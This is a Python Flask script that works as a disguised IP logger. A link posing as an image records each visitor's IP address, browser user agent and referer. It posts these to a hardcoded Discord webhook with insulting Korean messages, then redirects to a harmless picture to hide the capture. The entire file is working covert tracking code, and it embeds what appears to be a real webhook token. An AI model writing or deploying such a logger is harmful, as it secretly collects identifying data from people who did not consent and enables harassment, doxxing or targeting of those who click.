from flask import Flask, request, redirect, jsonify
import requests as req
import datetime

app = Flask(__name__)
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1436692747309285488/nh3U5kELELkZ6Odqh_dT-4N6xnvYWtwnITb1dTbjknbsmmKz1-0yck1Ia_KLLKKLP8oI"
FINAL_IMAGE_URL = "https://tse2.mm.bing.net/th/id/OIP.0BLoBQ8VCyqO8bwqzlk60gHaEK?pid=Api&P=0&h=180" 

@app.route('/trap-image/<file_id>', methods=['GET'])
def the_grand_heist(file_id):
    user_ip = request.remote_addr 
    user_agent = request.headers.get('User-Agent')
    referer = request.headers.get('Referer', '직접 접속')

    payload = {
        "content": f"**링크 클릭 ㄴㅇㅅ**",
        "embeds": [
            {
                "title": "**ㅄ**",
                "color": 16711680,
                "fields": [
                    {"name": "**IP 주소**", "value": f"`{user_ip}`", "inline": False},
                    {"name": "**USER-AGENT**", "value": f"```{user_agent}```", "inline": False},
                    {"name": "**접근 경로**", "value": f"`{referer}`", "inline": False},
                    {"name": "**시간**", "value": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S KST"), "inline": True},
                ]
            }
        ]
    }
    try:
        req.post(DISCORD_WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"웹훅 전송 중 개같은 오류 발생: {e}")

    return redirect(FINAL_IMAGE_URL, code=302)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)
